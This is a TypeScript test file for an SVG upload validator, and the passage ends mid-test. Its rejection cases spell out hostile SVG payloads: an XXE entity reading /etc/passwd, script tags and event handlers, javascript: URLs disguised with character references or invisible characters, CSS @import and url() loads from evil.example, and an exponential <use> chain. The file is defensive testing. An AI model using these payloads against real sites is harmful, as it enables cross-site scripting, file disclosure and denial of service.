import { describe, expect, it } from "vitest";
import { MAX_SVG_BYTES, SVG_MAX_DEPTH, SVG_MAX_ELEMENTS, SVG_MAX_FILTER_PRIMITIVES, SVG_MAX_USE } from "@/lib/canvas/limits";
import { checkSvg, looksLikeSvg } from "./canvas-svg";

const NS = 'xmlns="http://www.w3.org/2000/svg"';
const XLINK = 'xmlns:xlink="http://www.w3.org/1999/xlink"';
const PNG_DATA = "data:image/png;base64,iVBORw0KGgoAAAANSUhEUgAAAAEAAAABCAYAAAAfFcSJAAAADUlEQVR42mNk+M9QDwADhgGAWjR9awAAAABJRU5ErkJggg==";

const bytes = (s: string) => new TextEncoder().encode(s);
/** A valid file around `body`. */
const svg = (body: string, attrs = 'viewBox="0 0 120 40"') => `<svg ${NS} ${attrs}>${body}</svg>`;
const check = (s: string | Uint8Array) => checkSvg(typeof s === "string" ? bytes(s) : s);

/** The message of the rejection, or "accepted". */
function verdict(s: string | Uint8Array): string {
  try {
    check(s);
  } catch (err) {
    const e = err as { code?: string; status?: number; message: string };
    expect(e.code).toBe("invalid");
    expect(e.status).toBe(400);
    expect(e.message).toMatch(/^SVG rejected: .+ \(line \d+\)$/);
    return e.message;
  }
  return "accepted";
}

const rejects = (s: string | Uint8Array, reason: string | RegExp) => expect(verdict(s)).toMatch(reason);

describe("checkSvg accepts", () => {
  it("a plain SVG", () => {
    expect(check(svg('<rect width="120" height="40" rx="8"/>'))).toEqual({ width: 120, height: 40 });
  });

  it("gradients and a <style> block", () => {
    const file = svg(
      `<defs>
        <linearGradient id="fade" x1="0" x2="1"><stop offset="0" stop-color="#fff"/><stop offset="1" stop-color="#0a7"/></linearGradient>
        <radialGradient id="glow"><stop offset="0" stop-color="white"/><stop offset="1" stop-color="black" stop-opacity="0"/></radialGradient>
        <style type="text/css"><![CDATA[
          .bag { fill: url(#fade); stroke: #123; }
          text > tspan { font: 12px sans-serif }
        ]]></style>
      </defs>
      <rect class="bag" width="120" height="40" style="opacity:.9"/>
      <circle cx="20" cy="20" r="10" fill="url(#glow)"/>
      <text x="4" y="30">Shop &amp; pay <tspan>&#8364;5 &lt; &#x20AC;9</tspan></text>`,
    );
    expect(verdict(file)).toBe("accepted");
  });

  it("an embedded data:image/png, through href and through xlink:href", () => {
    expect(verdict(svg(`<image width="1" height="1" href="${PNG_DATA}"/>`))).toBe("accepted");
    expect(verdict(svg(`<image width="1" height="1" xlink:href="${PNG_DATA}"/>`, `${XLINK} viewBox="0 0 1 1"`))).toBe("accepted");
    for (const type of ["jpeg", "gif", "webp"]) expect(verdict(svg(`<image href="data:image/${type};base64,AAAA"/>`))).toBe("accepted");
  });

  it("an XML declaration, a UTF-8 byte order mark and comments around the root", () => {
    const file = `<?xml version="1.0" encoding="UTF-8" standalone="no"?>\n<!-- made by hand -->\n${svg("<g/>")}\n<!-- end -->\n`;
    expect(verdict(file)).toBe("accepted");
    expect(verdict(`<?xml version='1.0' encoding='utf-8'?>${svg("")}`)).toBe("accepted");
    expect(verdict(new Uint8Array([0xef, 0xbb, 0xbf, ...bytes(file)]))).toBe("accepted");
  });

  it("symbols, use, masks, markers, patterns, clip paths and filters", () => {
    const file = svg(
      `<defs>
        <symbol id="tick" viewBox="0 0 10 10"><path d="M1 5l3 3 5-7"/></symbol>
        <clipPath id="clip"><rect width="10" height="10"/></clipPath>
        <mask id="m"><rect width="10" height="10" fill="white"/></mask>
        <pattern id="dots" width="4" height="4" patternUnits="userSpaceOnUse"><circle cx="2" cy="2" r="1"/></pattern>
        <marker id="arrow" markerWidth="6" markerHeight="6"><polygon points="0,0 6,3 0,6"/></marker>
        <filter id="soft"><feGaussianBlur stdDeviation="2"/><feComponentTransfer><feFuncA type="linear" slope=".5"/></feComponentTransfer><feMerge><feMergeNode/><feMergeNode in="SourceGraphic"/></feMerge></filter>
      </defs>
      <use href="#tick" x="2"/><use xlink:href="#tick" x="20"/>
      <g clip-path="url(#clip)" mask="url(#m)" filter="url(#soft)"><ellipse cx="5" cy="5" rx="4" ry="3" fill="url(#dots)"/></g>
      <line x1="0" y1="0" x2="9" y2="9" marker-end="url(#arrow)"/><polyline points="0,0 1,1"/>
      <text><textPath href="#p">along</textPath></text><title>Tick</title><desc>A tick in a bag</desc>`,
      `${XLINK} viewBox="0 0 40 40" xml:space="preserve" xml:lang="en"`,
    );
    expect(verdict(file)).toBe("accepted");
  });

  it("ids that are property names of a plain object", () => {
    expect(verdict(svg('<g id="constructor"/><g id="__proto__"/><use href="#constructor"/><use href="#toString"/>'))).toBe("accepted");
  });
});

describe("checkSvg reads the size", () => {
  it("from width and height as plain numbers", () => {
    expect(check(svg("", 'width="300" height="150"'))).toEqual({ width: 300, height: 150 });
  });

  it("from width and height in px, rounded", () => {
    expect(check(svg("", 'width="24.4px" height="15.5px" viewBox="0 0 2 2"'))).toEqual({ width: 24, height: 16 });
  });

  it("from the viewBox when width and height are not plain numbers", () => {
    expect(check(svg("", 'width="100%" height="2em" viewBox="0 0 640 480"'))).toEqual({ width: 640, height: 480 });
    expect(check(svg("", 'viewBox="-10,-10,20.2,39.6"'))).toEqual({ width: 20, height: 40 });
  });

  it("as unknown when neither gives pixels", () => {
    expect(check(svg("", 'width="100%" height="100%"'))).toEqual({ width: null, height: null });
    expect(check(svg("", 'viewBox="0 0 0 10"'))).toEqual({ width: null, height: null });
    expect(check(svg("", 'viewBox="0 0 ten 10"'))).toEqual({ width: null, height: null });
  });
});

describe("checkSvg rejects: encoding", () => {
  it("bytes that are not UTF-8", () => {
    rejects(new Uint8Array([...bytes(`<svg ${NS} viewBox="0 0 1 1"><title>`), 0xe9, 0x74, 0xe9, ...bytes("</title></svg>")]), "not valid UTF-8");
  });

  it("U+0000", () => {
    rejects(svg("<title>a\u0000b</title>"), "U+0000 is not allowed (line 1)");
  });

  it("a control character that XML cannot hold", () => {
    rejects(svg("<title>a\u000bb</title>"), "control character");
  });

  it("a UTF-16 little-endian byte order mark", () => {
    const body = svg("");
    const utf16 = new Uint8Array(2 + body.length * 2);
    utf16.set([0xff, 0xfe]);
    for (let i = 0; i < body.length; i++) utf16[2 + i * 2] = body.charCodeAt(i);
    rejects(utf16, "byte order mark that is not UTF-8");
  });

  it("a UTF-16 big-endian byte order mark", () => {
    rejects(new Uint8Array([0xfe, 0xff, 0x00, 0x3c]), "byte order mark that is not UTF-8");
  });

  it("a UTF-32 byte order mark", () => {
    rejects(new Uint8Array([0x00, 0x00, 0xfe, 0xff, 0x00, 0x00, 0x00, 0x3c]), "byte order mark that is not UTF-8");
    rejects(new Uint8Array([0xff, 0xfe, 0x00, 0x00, 0x3c, 0x00, 0x00, 0x00]), "byte order mark that is not UTF-8");
  });

  it("an XML declaration that names another encoding [180]", () => {
    rejects(`<?xml version="1.0" encoding="UTF-16"?>${svg("")}`, 'the encoding "UTF-16" is not allowed');
    rejects(`<?xml version="1.0" encoding="ISO-8859-1"?>${svg("")}`, 'the encoding "ISO-8859-1" is not allowed');
    // UTF-7 would let `+ADw-script+AD4-` pass as text.
    rejects(`<?xml version="1.0" encoding="UTF-7"?>${svg("")}`, 'the encoding "UTF-7" is not allowed');
  });

  it("an XML declaration it does not recognise", () => {
    rejects(`<?xml version="1.1"?>${svg("")}`, "the XML declaration is not recognised");
    rejects(`<?xml encoding="UTF-8"?>${svg("")}`, "the XML declaration is not recognised");
    rejects(`<?xml version="1.0" encoding="UTF-8" charset="x"?>${svg("")}`, "the XML declaration is not recognised");
  });
});

describe("checkSvg rejects: declarations and processing instructions", () => {
  it("a DOCTYPE", () => {
    rejects(
      `<?xml version="1.0"?>\n<!DOCTYPE svg PUBLIC "-//W3C//DTD SVG 1.1//EN" "http://www.w3.org/Graphics/SVG/1.1/DTD/svg11.dtd">\n${svg("")}`,
      "SVG rejected: <!DOCTYPE is not allowed (line 2)",
    );
  });

  it("an entity declaration [81]", () => {
    rejects(`<!DOCTYPE svg [\n<!ENTITY xxe SYSTEM "file:///etc/passwd">\n]>\n${svg("<text>&xxe;</text>")}`, "<!DOCTYPE is not allowed (line 1)");
    rejects(svg('<!ENTITY lol "lol">'), "<!ENTITY is not allowed");
    rejects(svg('<!-- <!ENTITY lol "lol"> -->'), "<!ENTITY is not allowed");
    rejects(svg("<style><![CDATA[ <!doctype svg> ]]></style>"), "<!DOCTYPE is not allowed");
  });

  it("an entity that is not one of the five predefined ones", () => {
    rejects(svg("<text>&xxe;</text>"), "the reference &xxe; is not allowed");
    rejects(svg("<text>&nbsp;</text>"), "the reference &nbsp; is not allowed");
    rejects(svg('<rect fill="&colour;"/>'), "the reference &colour; is not allowed");
    rejects(svg("<text>fish & chips</text>"), "is not allowed");
    rejects(svg("<text>&#0;</text>"), "the reference &#0; is not allowed");
    rejects(svg("<text>&#xD800;</text>"), "the reference &#xD800; is not allowed");
    rejects(svg("<text>&#x110000;</text>"), "the reference &#x110000; is not allowed");
  });

  it("a processing instruction", () => {
    rejects(`<?xml-stylesheet type="text/css" href="https://evil.example/x.css"?>${svg("")}`, "a processing instruction is not allowed (line 1)");
    rejects(svg('<?php echo "x" ?>'), "a processing instruction is not allowed");
    rejects(`${svg("")}<?late x?>`, "a processing instruction is not allowed");
  });

  it("an XML declaration that is not on the first line", () => {
    rejects(`\n<?xml version="1.0"?>${svg("")}`, "the XML declaration must be the very first thing in the file (line 2)");
    rejects(`<!-- x --><?xml version="1.0"?>${svg("")}`, "the XML declaration must be the very first thing");
  });

  it("markup declarations it does not know", () => {
    rejects(svg("<!ELEMENT svg ANY>"), "markup that is not recognised");
    rejects(svg("<![INCLUDE[ x ]]>"), "markup that is not recognised");
  });
});

describe("checkSvg rejects: the root and namespaces", () => {
  it("a root that is not svg", () => {
    rejects('<html xmlns="http://www.w3.org/1999/xhtml"><body/></html>', "the root element must be <svg>, not <html> (line 1)");
    rejects(`<g ${NS}/>`, "the root element must be <svg>, not <g>");
    rejects(`<SVG ${NS} viewBox="0 0 1 1"/>`, "the root element must be <svg>, not <SVG>");
    rejects("", "there is no <svg> element");
    rejects("<!-- only a comment -->", "there is no <svg> element");
  });

  it("a missing xmlns [82]", () => {
    rejects('<svg viewBox="0 0 1 1"><rect/></svg>', 'the <svg> element needs xmlns="http://www.w3.org/2000/svg" (line 1)');
  });

  it("an xmlns that is not the SVG namespace", () => {
    rejects('<svg xmlns="http://www.w3.org/1999/xhtml" viewBox="0 0 1 1"/>', 'xmlns must be "http://www.w3.org/2000/svg"');
    rejects('<svg xmlns="http://www.w3.org/2000/svg " viewBox="0 0 1 1"/>', "xmlns must be");
    rejects(svg('<g xmlns=""><rect/></g>'), "xmlns must be");
    rejects(svg('<rect xmlns="http://www.w3.org/1999/xhtml"/>'), "xmlns must be");
  });

  it("a root without a viewBox and without both width and height", () => {
    rejects(`<svg ${NS}/>`, "the <svg> element needs a viewBox, or both width and height");
    rejects(`<svg ${NS} width="10"/>`, "the <svg> element needs a viewBox, or both width and height");
    rejects(`<svg ${NS} viewbox="0 0 1 1"/>`, "the <svg> element needs a viewBox, or both width and height");
  });

  it("a namespace declaration other than xlink", () => {
    rejects(svg("", 'xmlns:inkscape="http://www.inkscape.org/namespaces/inkscape" viewBox="0 0 1 1"'), "the namespace declaration xmlns:inkscape is not allowed");
    rejects(svg("", 'xmlns:h="http://www.w3.org/1999/xhtml" viewBox="0 0 1 1"'), "the namespace declaration xmlns:h is not allowed");
    rejects(svg("", 'XMLNS:xlink="http://www.w3.org/1999/xlink" viewBox="0 0 1 1"'), "the namespace declaration XMLNS:xlink is not allowed");
  });

  it("another prefix bound to the xlink namespace, and a foreign prefix on href [180]", () => {
    rejects(
      svg('<use x:href="https://evil.example/a.svg#b"/>', 'xmlns:x="http://www.w3.org/1999/xlink" viewBox="0 0 1 1"'),
      "the namespace declaration xmlns:x is not allowed",
    );
    rejects(svg('<use x:href="#b"/>'), "the attribute x:href uses a prefix that is not declared");
    rejects(svg('<use XLINK:href="#b"/>', `${XLINK} viewBox="0 0 1 1"`), "the attribute XLINK:href uses a prefix that is not declared");
  });

  it("xmlns:xlink bound to something else", () => {
    rejects(svg("", 'xmlns:xlink="http://www.w3.org/1999/xhtml" viewBox="0 0 1 1"'), "the namespace declaration xmlns:xlink is not allowed");
  });

  it("the xlink prefix without its declaration", () => {
    rejects(svg('<use xlink:href="#a"/>'), "the xlink prefix is used without xmlns:xlink");
    // Declared on a sibling is not declared here.
    rejects(svg(`<g ${XLINK}/><use xlink:href="#a"/>`), "the xlink prefix is used without xmlns:xlink");
    expect(verdict(svg(`<g ${XLINK}><use xlink:href="#a"/></g>`))).toBe("accepted");
    expect(verdict(svg(`<use xlink:href="#a" ${XLINK}/>`))).toBe("accepted");
  });
});

describe("checkSvg rejects: elements", () => {
  it("a <script> element, with its line [80]", () => {
    rejects(`<svg ${NS}\n     viewBox="0 0 10 10">\n  <rect width="10" height="10"/>\n  <script>alert(1)</script>\n</svg>`, /^SVG rejected: <script> is not allowed \(line 4\)$/);
  });

  it.each(["foreignObject", "iframe", "a", "animate", "set", "animateTransform", "animateMotion", "metadata", "switch", "audio", "video", "handler", "embed", "object", "link", "meta"])(
    "<%s>, which is not on the list",
    (name) => {
      rejects(svg(`<${name}></${name}>`), `<${name}> is not allowed`);
      rejects(svg(`<g><${name}/></g>`), `<${name}> is not allowed`);
    },
  );

  it("an element name in another letter case", () => {
    rejects(svg("<SCRIPT>alert(1)</SCRIPT>"), "<SCRIPT> is not allowed");
    rejects(svg("<Rect/>"), "<Rect> is not allowed");
    rejects(svg("<feimage/>"), "<feimage> is not allowed");
  });

  it("an element name with a prefix", () => {
    rejects(svg("<svg:script>alert(1)</svg:script>"), "<svg:script> is not allowed");
    rejects(svg("<xlink:rect/>", `${XLINK} viewBox="0 0 1 1"`), "<xlink:rect> is not allowed");
  });

  it("a filter primitive that does not exist", () => {
    rejects(svg("<filter><feScript/></filter>"), "<feScript> is not allowed");
  });

  it("a script inside a nested svg", () => {
    rejects(svg(`<svg ${NS} viewBox="0 0 1 1"><g><script href="#x"/></g></svg>`), "<script> is not allowed");
  });

  it("an element inside <style>", () => {
    rejects(svg("<style>a{}<g/></style>"), "<style> cannot hold elements");
  });
});

describe("checkSvg rejects: attributes", () => {
  it("an event handler attribute [81]", () => {
    rejects(`<svg ${NS} viewBox="0 0 1 1"\n onload="alert(1)"/>`, "the attribute onload is not allowed: event handlers are refused (line 2)");
    rejects(svg('<rect onclick="x()"/>'), "the attribute onclick is not allowed");
    rejects(svg('<image onerror="x()" href="#a"/>'), "the attribute onerror is not allowed");
    rejects(svg('<rect onbegin=""/>'), "the attribute onbegin is not allowed");
  });

  it("an event handler in another letter case", () => {
    rejects(svg("", 'viewBox="0 0 1 1" ONLOAD="alert(1)"'), "the attribute ONLOAD is not allowed");
    rejects(svg('<rect OnMouseOver="x()"/>'), "the attribute OnMouseOver is not allowed");
  });

  it("an event handler behind a prefix", () => {
    rejects(svg('<rect xlink:onload="x()"/>', `${XLINK} viewBox="0 0 1 1"`), "the attribute xlink:onload is not allowed");
    rejects(svg('<rect xml:onload="x()"/>'), "the attribute xml:onload is not allowed");
  });

  it("an event handler hidden after a value that holds >", () => {
    rejects(svg('<rect width="1" data-a=">" onmouseover="x()"/>'), "the attribute onmouseover is not allowed");
    rejects(svg("<rect data-a='\"' onfocus='x()'/>"), "the attribute onfocus is not allowed");
  });

  it("xml:base", () => {
    rejects(svg('<g xml:base="https://evil.example/"><use href="#a"/></g>'), "the attribute xml:base is not allowed");
    rejects(svg("", 'viewBox="0 0 1 1" XML:BASE="https://evil.example/"'), "the attribute XML:BASE is not allowed");
  });

  it("src", () => {
    rejects(svg('<image src="https://evil.example/x.png"/>'), "the attribute src is not allowed");
    rejects(svg('<image SRC="x.png"/>'), "the attribute SRC is not allowed");
  });

  it("a prefix that cannot be bound", () => {
    rejects(svg('<rect sodipodi:role="line"/>'), "the attribute sodipodi:role uses a prefix that is not declared");
    rejects(svg('<rect a:b:c="1"/>'), 'the attribute name "a:b:c" is not recognised');
  });
});

describe("checkSvg rejects: href", () => {
  it("an href that leaves the file [81]", () => {
    rejects(svg('<rect/>\n<use href="https://evil.example/sprite.svg#icon"/>'), "href must be a #fragment: a link out of the file is not allowed (line 2)");
    rejects(svg('<use href="//evil.example/sprite.svg#icon"/>'), "href must be a #fragment");
    rejects(svg('<use href="other.svg#icon"/>'), "href must be a #fragment");
    rejects(svg('<use href=""/>'), "href must be a #fragment");
    rejects(svg('<use href=" #a"/>'), "href must be a #fragment");
    rejects(svg('<use href="#a b"/>'), "href must be a #fragment");
  });

  it("an xlink:href that leaves the file", () => {
    rejects(svg('<use xlink:href="https://evil.example/a.svg#b"/>', `${XLINK} viewBox="0 0 1 1"`), "xlink:href must be a #fragment");
    rejects(svg('<linearGradient xlink:href="file:///etc/passwd"/>', `${XLINK} viewBox="0 0 1 1"`), "xlink:href must be a #fragment");
  });

  it("any other attribute whose name ends in :href", () => {
    rejects(svg('<use xml:href="https://evil.example/"/>'), "xml:href must be a #fragment");
  });

  it("a script URL in an href", () => {
    rejects(svg('<use href="javascript:alert(1)"/>'), "href must be a #fragment");
    rejects(svg('<image href="javascript:alert(1)"/>'), "href must be a #fragment or an embedded data:image");
    rejects(svg('<use href="#javascript:alert(1)"/>'), "javascript: in the value of href");
  });

  it("an image that loads from outside", () => {
    rejects(svg('<image href="https://evil.example/pixel.png"/>'), "href must be a #fragment or an embedded data:image");
    rejects(svg('<image href="/api/v1/tasks"/>'), "href must be a #fragment or an embedded data:image");
    rejects(svg('<feImage href="https://evil.example/pixel.png"/>'), "href must be a #fragment: a link out of the file");
  });

  it("a data URL that is not one of the four raster types", () => {
    const inner = Buffer.from(svg("<script>alert(1)</script>")).toString("base64");
    rejects(svg(`<image href="data:image/svg+xml;base64,${inner}"/>`), "href must be a #fragment or an embedded data:image");
    rejects(svg('<image href="data:text/html;base64,PHNjcmlwdD4="/>'), "href must be a #fragment or an embedded data:image");
    rejects(svg('<image href="data:image/png,raw"/>'), "href must be a #fragment or an embedded data:image");
    rejects(svg('<image href="DATA:image/png;base64,AAAA"/>'), "href must be a #fragment or an embedded data:image");
    rejects(svg('<image href="data:image/png;charset=x;base64,AAAA"/>'), "href must be a #fragment or an embedded data:image");
    rejects(svg('<image href="data:image/png;base64,AAAA#&lt;script&gt;"/>'), "href must be a #fragment or an embedded data:image");
  });

  it("a data URL on an element that is not image", () => {
    rejects(svg(`<use href="${PNG_DATA}"/>`), "href must be a #fragment: a link out of the file");
    rejects(svg(`<feImage href="${PNG_DATA}"/>`), "href must be a #fragment: a link out of the file");
  });
});

describe("checkSvg rejects: values and styles", () => {
  it("javascript: in a value", () => {
    rejects(svg('<rect fill="javascript:alert(1)"/>'), "javascript: in the value of fill");
    rejects(svg('<rect data-go="JaVaScRiPt:alert(1)"/>'), "javascript: in the value of data-go");
  });

  it("javascript: hidden behind character references in an attribute [83]", () => {
    rejects(svg('<rect data-go="&#106;avascript:alert(1)"/>'), "javascript: in the value of data-go");
    rejects(svg('<rect data-go="&#x6A;&#x61;vascript&#58;alert(1)"/>'), "javascript: in the value of data-go");
    rejects(svg('<use href="&#x6a;avascript:alert(1)"/>'), "href must be a #fragment");
  });

  it("javascript: split by tabs, line breaks or invisible characters", () => {
    rejects(svg('<rect data-go="java&#9;script:alert(1)"/>'), "javascript: in the value of data-go");
    rejects(svg('<rect data-go="java\nscript\n:alert(1)"/>'), "javascript: in the value of data-go");
    rejects(svg('<rect data-go="java&#x200B;script:alert(1)"/>'), "javascript: in the value of data-go");
  });

  it("@import in a <style> element", () => {
    rejects(svg("<style>\n@import url(https://evil.example/x.css);\n</style>"), "@import in a <style> element (line 1)");
    rejects(svg('<style>@IMPORT "https://evil.example/x.css";</style>'), "@import in a <style> element");
  });

  it("@import hidden behind character references in <style> [83]", () => {
    rejects(svg('<style>&#64;import "https://evil.example/x.css";</style>'), "@import in a <style> element");
    rejects(svg("<style>a{background:&#117;rl(https://evil.example/x)}</style>"), "a url( in a <style> element that is not url(#...)");
  });

  it("@import put together from text around a comment", () => {
    rejects(svg('<style>@im<!-- x -->port "https://evil.example/x.css";</style>'), "@import in a <style> element");
    rejects(svg('<style>@im<![CDATA[port "https://evil.example/x.css";]]></style>'), "@import in a <style> element");
  });

  it("@import and url( inside CDATA", () => {
    rejects(svg('<style><![CDATA[ @import "x.css"; ]]></style>'), "@import in a <style> element");
    rejects(svg("<style><![CDATA[ a { fill: url(https://evil.example/p.svg#x) } ]]></style>"), "a url( in a <style> element that is not url(#...)");
  });

  it("expression(", () => {
    rejects(svg('<rect style="width:expression(alert(1))"/>'), "expression( in the value of style");
    rejects(svg("<style>a{width:EXPRESSION(alert(1))}</style>"), "expression( in a <style> element");
  });

  it("a url( that is not url(# in a style attribute [81]", () => {
    rejects(svg('<rect style="fill:url(https://evil.example/p.svg#x)"/>'), "a url( in the value of style that is not url(#...)");
    rejects(svg("<rect style=\"background:URL( 'https://evil.example/x' )\"/>"), "a url( in the value of style that is not url(#...)");
    rejects(svg('<rect style="fill:url(#a) url(//evil.example/x)"/>'), "a url( in the value of style that is not url(#...)");
  });

  it("a url( that is not url(# in a <style> element [81]", () => {
    rejects(svg("<style>\nrect { fill: url(https://evil.example/p.svg#x) }\n</style>"), "a url( in a <style> element that is not url(#...)");
    rejects(svg("<style>@font-face{font-family:x;src:url(https://evil.example/f.woff2)}</style>"), "a url( in a <style> element");
    rejects(svg('<style>rect{fill:url("#a")}</style>'), "a url( in a <style> element that is not url(#...)");
  });

  it("a url( that is not url(# in a presentation attribute", () => {
    rejects(svg('<rect fill="url(https://evil.example/p.svg#x)"/>'), "a url( in the value of fill that is not url(#...)");
    rejects(svg('<rect filter="url(data:image/svg+xml,x#f)"/>'), "a url( in the value of filter that is not url(#...)");
    rejects(svg('<g mask="url(//evil.example/m.svg#m)"/>'), "a url( in the value of mask that is not url(#...)");
  });

  it("a CSS function that loads a file without url(", () => {
    rejects(svg('<style>a{background:image-set("https://evil.example/x.png" 1x)}</style>'), "image-set( in a <style> element");
    rejects(svg('<style>a{background:-webkit-image-set("https://evil.example/x.png" 1x)}</style>'), "image-set( in a <style> element");
    rejects(svg('<style>a{background:image("https://evil.example/x.png")}</style>'), "image( in a <style> element");
    rejects(svg('<rect style="background:src(\'https://evil.example/x.png\')"/>'), "src( in the value of style");
  });

  it("a backslash in a <style> element [180]", () => {
    rejects(svg("<style>a{background:\\75rl(https://evil.example/x)}</style>"), "a backslash in a <style> element");
    rejects(svg('<style>@\\69mport "x.css";</style>'), "a backslash in a <style> element");
    rejects(svg("<style><![CDATA[ a::after{content:'\\41'} ]]></style>"), "a backslash in a <style> element");
    rejects(svg("<style>a{b:&#92;75rl(x)}</style>"), "a backslash in a <style> element");
  });

  it("a backslash in a style attribute [180]", () => {
    rejects(svg('<rect style="fill:u\\72l(https://evil.example/x)"/>'), "a backslash in the value of style");
    rejects(svg('<rect style="fill:u&#x5c;72l(x)"/>'), "a backslash in the value of style");
  });

  it("a backslash in any other attribute, where CSS escapes work too", () => {
    rejects(svg('<rect fill="u\\72l(https://evil.example/x)"/>'), "a backslash in the value of fill");
  });

  it("url(#fragment) stays allowed", () => {
    expect(verdict(svg('<rect fill="url(#a)" style="stroke:URL(#b);mask:url(#c)"/><style>rect{filter:url(#d)}</style>'))).toBe("accepted");
  });
});

describe("checkSvg rejects: CDATA", () => {
  it("a CDATA section outside <style>", () => {
    rejects(svg("<text><![CDATA[<script>alert(1)</script>]]></text>"), "a CDATA section is only allowed inside <style>");
    rejects(svg("<![CDATA[x]]>"), "a CDATA section is only allowed inside <style>");
    rejects(`<![CDATA[x]]>${svg("")}`, "a CDATA section is only allowed inside <style>");
  });

  it("a CDATA section that is not closed", () => {
    rejects(svg("<style><![CDATA[ a{} </style>"), "a CDATA section is not closed");
  });

  it("]]> in plain text", () => {
    rejects(svg("<text>a ]]> b</text>"), "]]> outside a CDATA section");
  });
});

describe("checkSvg rejects: the size of the tree", () => {
  it(`more than ${SVG_MAX_ELEMENTS} elements`, () => {
    // The root counts as one.
    const rects = (n: number) => Array.from({ length: n }, () => "<rect/>").join("\n");
    expect(verdict(svg(rects(SVG_MAX_ELEMENTS - 1)))).toBe("accepted");
    rejects(svg(rects(SVG_MAX_ELEMENTS)), /^SVG rejected: more than 5,000 elements \(line 5000\)$/);
  });

  it(`nesting deeper than ${SVG_MAX_DEPTH}`, () => {
    const nest = (n: number) => `${"<g>".repeat(n)}${"</g>".repeat(n)}`;
    expect(verdict(svg(nest(SVG_MAX_DEPTH - 1)))).toBe("accepted");
    rejects(svg(nest(SVG_MAX_DEPTH)), "elements nested more than 32 deep");
    rejects(svg(`${"<g>".repeat(SVG_MAX_DEPTH - 1)}<rect/>${"</g>".repeat(SVG_MAX_DEPTH - 1)}`), "elements nested more than 32 deep");
  });

  it(`more than ${SVG_MAX_USE} <use> elements`, () => {
    const uses = (n: number) => `<rect id="r"/>${'<use href="#r"/>'.repeat(n)}`;
    expect(verdict(svg(uses(SVG_MAX_USE)))).toBe("accepted");
    rejects(svg(uses(SVG_MAX_USE + 1)), "more than 200 <use> elements");
  });

  it(`more than ${SVG_MAX_FILTER_PRIMITIVES} filter primitives in the file`, () => {
    const filters = (n: number) => `<filter id="a">${"<feOffset/>".repeat(n - 1)}</filter><filter id="b"><feTurbulence/></filter>`;
    expect(verdict(svg(filters(SVG_MAX_FILTER_PRIMITIVES)))).toBe("accepted");
    rejects(svg(filters(SVG_MAX_FILTER_PRIMITIVES + 1)), "more than 20 filter primitives");
  });

  it("a <use> that points at content that holds another <use> [180]", () => {
    rejects(svg('<rect id="a"/><g id="b"><use href="#a"/></g>\n<use href="#b"/>'), 'a <use> points at "b", which holds another <use> (line 2)');
  });

  it("a <use> that points at a <use>", () => {
    rejects(svg('<rect id="a"/><use id="b" href="#a"/><use href="#b"/>'), 'a <use> points at "b", which holds another <use>');
  });

  it("a <use> that points at a subtree declared later", () => {
    rejects(svg('<use href="#late"/><defs><symbol id="late"><g><g><use href="#a"/></g></g></symbol></defs><rect id="a"/>'), 'a <use> points at "late"');
  });

  it("a <use> that points at its own ancestor, or at itself", () => {
    rejects(svg('<g id="loop"><use href="#loop"/></g>'), 'a <use> points at "loop"');
    rejects(svg('<use id="me" href="#me"/>'), 'a <use> points at "me"');
    rejects(svg('<use href="#root"/>', 'id="root" viewBox="0 0 1 1"'), 'a <use> points at "root"');
  });

  it("a nested <use> through xlink:href, through xml:id, and through a repeated id", () => {
    rejects(svg('<rect id="a"/><g id="b"><use xlink:href="#a"/></g><use xlink:href="#b"/>', `${XLINK} viewBox="0 0 1 1"`), 'a <use> points at "b"');
    rejects(svg('<rect id="a"/><g xml:id="b"><use href="#a"/></g><use href="#b"/>'), 'a <use> points at "b"');
    rejects(svg('<rect id="a"/><g id="b"/><g id="b"><use href="#a"/></g><use href="#b"/>'), 'a <use> points at "b"');
    rejects(svg('<rect id="a"/><g id="__proto__"><use href="#a"/></g><use href="#__proto__"/>'), 'a <use> points at "__proto__"');
  });

  it("the exponential <use> chain that the rule exists for", () => {
    const levels = Array.from({ length: 12 }, (_, i) => `<g id="l${i + 1}">${`<use href="#l${i}"/>`.repeat(10)}</g>`).join("");
    rejects(svg(`<rect id="l0"/>${levels}`), 'a <use> points at "l1", which holds another <use>');
  });
});

describe("checkSvg rejects: what the tokenizer does not recognise", () => {
  it("an unterminated comment", () => {
    rejects(svg("<rect/>\n<!-- <script>alert(1)</script>"), "a comment is not closed (line 2)");
    rejects(svg("<!-->"), "a comment is not closed");
  });

  it("a comment that holds --", () => {
    rejects(svg("<!-- a -- b -->"), "a comment holds --");
    rejects(svg("<!-- a --->"), "a comment holds --");
  });

  it("an unquoted attribute", () => {
    rejects(svg("<rect width=10/>"), "the value of width is not in quotes");
    rejects(svg("<rect width=10 onload=alert(1)>"), "the value of width is not in quotes");
  });

  it("a duplicate attribute", () => {
    rejects(svg('<use href="#a" href="https://evil.example/x.svg#a"/>'), "the attribute href appears twice");
    rejects(svg('<rect fill="red" fill="blue"/>'), "the attribute fill appears twice");
  });

  it("< inside an attribute value", () => {
    rejects(svg('<rect data-a="<script>"/>'), "< inside the value of data-a");
    expect(verdict(svg('<rect data-a="&lt;b&gt;"/>'))).toBe("accepted");
  });

  it("an attribute without a value", () => {
    rejects(svg("<rect hidden/>"), "the attribute hidden has no value");
    rejects(svg('<rect width ="1" height/>'), "the attribute height has no value");
  });

  it("attributes that are not separated by a space", () => {
    rejects(svg('<rect width="1"height="1"/>'), "attributes must be separated by a space");
  });

  it("an attribute value that is not closed", () => {
    rejects(svg('<rect width="1/>'), "the value of width is not closed");
  });

  it("an attribute name it does not recognise", () => {
    rejects(svg('<rect "onload"="x"/>'), "is not recognised");
    rejects(svg('<rect =""/>'), "is not recognised");
    rejects(svg('<rect 1a="x"/>'), 'the attribute name "1a" is not recognised');
    rejects(svg('<rect é="x"/>'), "is not recognised");
  });

  it("a tag that is not closed", () => {
    rejects(`<svg ${NS} viewBox="0 0 1 1"`, "a tag is not closed");
    rejects(svg("<rect"), "a tag is not closed");
    rejects(svg('<rect width="1" <script>alert(1)</script>'), "a tag is not closed");
    rejects(svg("</g"), "does not close");
  });

  it("an element that is not closed", () => {
    rejects(`<svg ${NS} viewBox="0 0 1 1">\n<g>\n<rect/>`, "<g> is not closed (line 2)");
  });

  it("an end tag that does not match", () => {
    rejects(svg("<g></defs>"), "</defs> does not close <g>");
    rejects(svg("<g></G>"), "</G> does not close <g>");
    rejects(svg("<g></g x>"), "</g x> does not close <g>");
    rejects(`${svg("")}</svg>`, "</svg> does not close any element");
  });

  it("a < that does not start a tag", () => {
    rejects(svg("<text>1 < 2</text>"), "a < that does not start a tag");
    rejects(svg("< rect/>"), "a < that does not start a tag");
